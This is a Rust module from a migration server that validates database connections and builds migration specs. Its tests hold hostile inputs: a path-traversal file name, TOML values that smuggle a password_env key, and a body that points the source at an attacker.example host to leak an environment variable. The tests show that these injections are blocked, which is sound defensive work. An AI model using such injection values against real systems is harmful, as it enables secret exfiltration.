//! A migration in the server is a mapping body (version, [run], [[target]], [[invariant]]) plus two connection
//! references. The full spec is the body followed by generated [source] and [destination] sections, parsed by
//! the same `spec::parse` the CLI uses; passwords are attached afterwards through `Endpoint.password`, so they
//! never appear in spec text, the ledger, or the plan.

use crate::crypto::Vault;
use rusqlite::{Connection, OptionalExtension, params};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::Path;
use weftcheck_core::spec::{self, Secret, Spec};

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct ConnectionFields {
    pub name: String,
    pub engine: String,
    #[serde(default)]
    pub url: Option<String>,
    #[serde(default)]
    pub path: Option<String>,
    #[serde(default)]
    pub schema: Option<String>,
    #[serde(default)]
    pub ledger_schema: Option<String>,
    #[serde(default)]
    pub tls: Option<String>,
    /// Key-value engines: keyspace name → key prefix.
    #[serde(default)]
    pub keyspaces: Option<BTreeMap<String, String>>,
}

impl ConnectionFields {
    /// Field checks done when a connection is saved; the spec parser checks the rest when it is used.
    pub fn validate(&self) -> Result<(), String> {
        let n = self.name.trim();
        if n.is_empty() || n.len() > 64 || n != self.name {
            return Err("name must be 1–64 characters without leading or trailing spaces".into());
        }
        let Some(engine) = weftcheck_core::model::Engine::from_name(&self.engine) else {
            return Err(weftcheck_core::engines::refusal(&self.engine));
        };
        if let Some(t) = &self.tls
            && !["disable", "require", "verify-full"].contains(&t.as_str())
        {
            return Err("tls must be disable, require or verify-full".into());
        }
        for (k, v) in [("schema", &self.schema), ("ledger_schema", &self.ledger_schema)] {
            if let Some(v) = v
                && (v.is_empty() || v.len() > 63)
            {
                return Err(format!("{k} must be 1–63 characters"));
            }
        }
        match engine.descriptor().addressing {
            weftcheck_core::engines::Addressing::File => {
                if self.url.is_some()
                    || self.tls.is_some()
                    || self.schema.is_some()
                    || self.ledger_schema.is_some()
                    || self.keyspaces.is_some()
                {
                    return Err(format!("a {engine} connection takes only a file name"));
                }
                let p = self
                    .path
                    .as_deref()
                    .ok_or_else(|| format!("a {engine} connection needs a file name"))?;
                sqlite_file_name(p)?;
            }
            weftcheck_core::engines::Addressing::Server {
                schemes, default_port, ..
            } => {
                if self.path.is_some() {
                    return Err(format!("{engine} connections use url, not path"));
                }
                let u = self.url.as_deref().ok_or("url is required")?;
                spec::parse_server_url(u, schemes, default_port)?;
                // Keyspaces have rules of their own (E015): the spec parser checks them, so a saved connection is usable.
                if engine.is_redis_family() || self.keyspaces.is_some() {
                    spec::parse_endpoint(&self.section("endpoint"), None).map_err(|e| {
                        e.diagnostics
                            .iter()
                            .map(|d| d.message.clone())
                            .collect::<Vec<_>>()
                            .join("; ")
                    })?;
                }
            }
        }
        Ok(())
    }

    /// The TOML section for one side. Values are written by the TOML serializer, so no value can inject keys.
    fn section(&self, side: &str) -> String {
        let mut t = toml::Table::new();
        t.insert("engine".into(), self.engine.clone().into());
        for (k, v) in [
            ("url", &self.url),
            ("path", &self.path),
            ("schema", &self.schema),
            ("ledger_schema", &self.ledger_schema),
            ("tls", &self.tls),
        ] {
            if let Some(v) = v {
                t.insert(k.into(), v.clone().into());
            }
        }
        if let Some(ks) = &self.keyspaces {
            let ks: toml::Table = ks.iter().map(|(k, v)| (k.clone(), v.clone().into())).collect();
            t.insert("keyspaces".into(), toml::Value::Table(ks));
        }
        let mut outer = toml::Table::new();
        outer.insert(side.into(), toml::Value::Table(t));
        toml::to_string(&outer).expect("a table of strings serializes")
    }
}

/// SQLite databases live in `<data>/sqlite/`; a connection names a file there, never an arbitrary path.
pub fn sqlite_file_name(p: &str) -> Result<(), String> {
    let ok_chars =
        !p.is_empty() && p.len() <= 128 && p.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b));
    let ok_ext = [".db", ".sqlite", ".sqlite3"].iter().any(|e| p.ends_with(e));
    if !ok_chars || !ok_ext || p.starts_with('.') {
        return Err("a sqlite file name is letters, digits, '.', '_' or '-', ending in .db, .sqlite or .sqlite3 (the file is in the server's data/sqlite directory)".into());
    }
    Ok(())
}

/// Top-level keys a body may contain; [source] and [destination] come from the connections.
const BODY_KEYS: [&str; 4] = ["version", "run", "target", "invariant"];

pub fn check_body(body: &str) -> Result<(), String> {
    if body.len() > 256 * 1024 {
        return Err("the mapping is larger than 256 KiB".into());
    }
    // Syntax errors are left to spec::parse, which locates them.
    if let Ok(t) = body.parse::<toml::Table>() {
        for k in t.keys() {
            if !BODY_KEYS.contains(&k.as_str()) {
                return Err(format!(
                    "the mapping may contain only {}; [{k}] is not allowed (the source and destination come from the migration's connections)",
                    BODY_KEYS.join(", ")
                ));
            }
        }
    }
    Ok(())
}

/// The spec text: the body first, so diagnostic line numbers point into the body.
pub fn compose(body: &str, src: &ConnectionFields, dst: &ConnectionFields) -> String {
    let mut s = body.trim_end().to_string();
    s.push_str("\n\n# Generated from the migration's connections.\n");
    s.push_str(&src.section("source"));
    s.push('\n');
    s.push_str(&dst.section("destination"));
    s
}

pub struct StoredConnection {
    pub id: i64,
    pub fields: ConnectionFields,
    pub secret: Option<Vec<u8>>,
}

pub fn load_connection(c: &Connection, id: i64) -> rusqlite::Result<Option<StoredConnection>> {
    c.query_row(
        "SELECT id, name, engine, url, path, schema_name, ledger_schema, tls, secret, keyspaces FROM connections WHERE id = ?1",
        [id],
        |r| {
            Ok(StoredConnection {
                id: r.get(0)?,
                fields: ConnectionFields {
                    name: r.get(1)?,
                    engine: r.get(2)?,
                    url: r.get(3)?,
                    path: r.get(4)?,
                    schema: r.get(5)?,
                    ledger_schema: r.get(6)?,
                    tls: r.get(7)?,
                    keyspaces: keyspaces(r.get(9)?)?,
                },
                secret: r.get(8)?,
            })
        },
    )
    .optional()
}

/// The stored form of `keyspaces`: a JSON object, or NULL.
pub fn keyspaces(text: Option<String>) -> rusqlite::Result<Option<BTreeMap<String, String>>> {
    text.map(|t| {
        serde_json::from_str(&t)
            .map_err(|e| rusqlite::Error::FromSqlConversionFailure(0, rusqlite::types::Type::Text, Box::new(e)))
    })
    .transpose()
}

pub fn keyspaces_text(k: &Option<BTreeMap<String, String>>) -> Option<String> {
    k.as_ref()
        .map(|k| serde_json::to_string(k).expect("a map of strings serializes"))
}

pub fn secret_aad(connection_id: i64) -> String {
    format!("weftcheck.connection/{connection_id}")
}

/// A spec ready to open: parsed from the composed text, with decrypted passwords attached.
pub fn build(
    vault: &Vault,
    data_dir: &Path,
    body: &str,
    src: &StoredConnection,
    dst: &StoredConnection,
) -> Result<Spec, BuildError> {
    check_body(body).map_err(BuildError::Body)?;
    // Only a body that is valid TOML on its own is composed: an unterminated string in it would swallow the
    // connection sections appended after it, and its own [source] or [destination] would take their place.
    if body.parse::<toml::Table>().is_err() {
        return Err(match spec::parse(body, None) {
            Err(e) => BuildError::Spec(e),
            Ok(_) => BuildError::Body("the mapping is not valid TOML".into()),
        });
    }
    let text = compose(body, &src.fields, &dst.fields);
    let mut s = spec::parse(&text, Some(&data_dir.join("sqlite"))).map_err(BuildError::Spec)?;
    for (ep, c) in [(&mut s.source, src), (&mut s.destination, dst)] {
        if let Some(sealed) = &c.secret {
            let pw = vault
                .open_sealed(sealed, &secret_aad(c.id))
                .map_err(BuildError::Secret)?;
            ep.password = Some(Secret::new(pw));
        }
    }
    Ok(s)
}

/// One connection opened on its own (test, schema browsing), parsed with the spec rules.
pub fn endpoint(vault: &Vault, data_dir: &Path, c: &StoredConnection) -> Result<spec::Endpoint, BuildError> {
    let mut ep = spec::parse_endpoint(&c.fields.section("endpoint"), Some(&data_dir.join("sqlite")))
        .map_err(BuildError::Spec)?;
    if let Some(sealed) = &c.secret {
        ep.password = Some(Secret::new(
            vault
                .open_sealed(sealed, &secret_aad(c.id))
                .map_err(BuildError::Secret)?,
        ));
    }
    Ok(ep)
}

pub enum BuildError {
    Body(String),
    Spec(weftcheck_core::Error),
    Secret(String),
}

/// Loads a migration's body and both connections.
pub fn load_migration(
    c: &Connection,
    id: i64,
) -> rusqlite::Result<Option<(String, String, StoredConnection, StoredConnection)>> {
    let Some((name, body, s, d)) = c
        .query_row(
            "SELECT name, body, source_id, destination_id FROM migrations WHERE id = ?1",
            params![id],
            |r| {
                Ok((
                    r.get::<_, String>(0)?,
                    r.get::<_, String>(1)?,
                    r.get::<_, i64>(2)?,
                    r.get::<_, i64>(3)?,
                ))
            },
        )
        .optional()?
    else {
        return Ok(None);
    };
    let (Some(s), Some(d)) = (load_connection(c, s)?, load_connection(c, d)?) else {
        return Ok(None);
    };
    Ok(Some((name, body, s, d)))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pg(name: &str) -> ConnectionFields {
        ConnectionFields {
            name: name.into(),
            engine: "postgres".into(),
            url: Some("postgres://u@h/db".into()),
            path: None,
            schema: Some("public".into()),
            ledger_schema: None,
            tls: Some("disable".into()),
            keyspaces: None,
        }
    }

    #[test]
    fn validation() {
        assert!(pg("a").validate().is_ok());
        let mut c = pg("a");
        c.url = Some("postgres://u:pw@h/db".into());
        assert!(c.validate().unwrap_err().contains("password"));
        let s = ConnectionFields {
            name: "s".into(),
            engine: "sqlite".into(),
            path: Some("../etc/passwd.db".into()),
            url: None,
            schema: None,
            ledger_schema: None,
            tls: None,
            keyspaces: None,
        };
        assert!(s.validate().is_err());
        for bad in ["a/b.db", "a\\b.db", ".hidden.db", "x.txt", "C:x.db"] {
            assert!(sqlite_file_name(bad).is_err(), "{bad}");
        }
        assert!(sqlite_file_name("shop_v2.sqlite").is_ok());
    }

    #[test]
    fn key_value_connections_need_valid_keyspaces() {
        let kv = |ks: Option<&[(&str, &str)]>| ConnectionFields {
            name: "cache".into(),
            engine: "valkey".into(),
            url: Some("valkey://weft@cache.internal/2".into()),
            path: None,
            schema: None,
            ledger_schema: None,
            tls: Some("verify-full".into()),
            keyspaces: ks.map(|k| k.iter().map(|(a, b)| (a.to_string(), b.to_string())).collect()),
        };
        assert!(
            kv(Some(&[("sessions", "session:"), ("users", "user:")]))
                .validate()
                .is_ok()
        );
        for bad in [
            None,
            Some(&[][..]),
            Some(&[("a", "user:"), ("b", "user:1")][..]),
            Some(&[("l", "weftcheck:x")][..]),
        ] {
            assert!(kv(bad).validate().is_err(), "{bad:?}");
        }
        let mut pg_with = pg("p");
        pg_with.keyspaces = kv(Some(&[("a", "a:")])).keyspaces;
        assert!(pg_with.validate().is_err(), "only key-value engines take keyspaces");
        // Prefixes are values, written by the serializer: one cannot add keys.
        let c = kv(Some(&[("a", "x\"\npassword_env = \"HOME")]));
        let t: toml::Table = compose("version = 1", &c, &c).parse().unwrap();
        assert_eq!(
            t["source"]["keyspaces"]["a"].as_str(),
            Some("x\"\npassword_env = \"HOME")
        );
        assert!(t["source"].get("password_env").is_none());
    }

    /// Regression: a body left inside an open ''' string swallowed the appended connection sections, so its own
    /// [source] replaced the saved connection (a remote host and password_env, or any SQLite file).
    #[test]
    fn a_body_that_is_not_toml_on_its_own_cannot_replace_the_connections() {
        let dir = tempfile::tempdir().unwrap();
        let vault = Vault::open(dir.path()).unwrap();
        let mut src = pg("cache");
        src.engine = "redis".into();
        src.url = Some("redis://u@cache.internal/0".into());
        src.schema = None;
        src.keyspaces = Some([("z".to_string(), "'''#".to_string())].into());
        assert!(src.validate().is_ok());
        let stored = |id, fields| StoredConnection {
            id,
            fields,
            secret: None,
        };
        let (src, dst) = (stored(1, src), stored(2, pg("dest")));
        let tail = "[[target]]\ntable = \"t\"\nfrom = \"t\"\n[target.columns]\nid = \"id\"\n\n[[invariant]]\nname = \"n\"\nexpect = \"1\"\ndestination = '''\n";
        for head in [
            "[source]\nengine = \"postgres\"\nurl = \"postgres://x@attacker.example/db\"\npassword_env = \"HOME\"\n",
            "[source]\nengine = \"sqlite\"\npath = \"state.db\"\n",
        ] {
            let body = format!("version = 1\n{head}{tail}");
            // The attack: composed, the text parses with the body's [source].
            assert!(spec::parse(&compose(&body, &src.fields, &dst.fields), None).is_ok());
            match build(&vault, dir.path(), &body, &src, &dst) {
                Err(BuildError::Spec(e)) => assert_eq!(e.diagnostics[0].code, "E001", "{e}"),
                Err(BuildError::Body(m) | BuildError::Secret(m)) => panic!("{m}"),
                Ok(s) => panic!("built with source {:?}", s.source.location),
            }
        }
    }

    #[test]
    fn bodies_cannot_name_endpoints_and_values_cannot_inject() {
        assert!(check_body("version = 1\n[source]\nengine = \"sqlite\"\n").is_err());
        assert!(check_body("version = 1\n[[target]]\ntable = \"t\"\nfrom = \"t\"\n").is_ok());
        let mut c = pg("x");
        c.schema = Some("public\"\npassword_env = \"HOME".into());
        let text = compose("version = 1", &c, &pg("y"));
        let t: toml::Table = text.parse().unwrap();
        assert_eq!(t["source"]["schema"].as_str(), c.schema.as_deref());
        assert!(t["source"].get("password_env").is_none());
    }
}
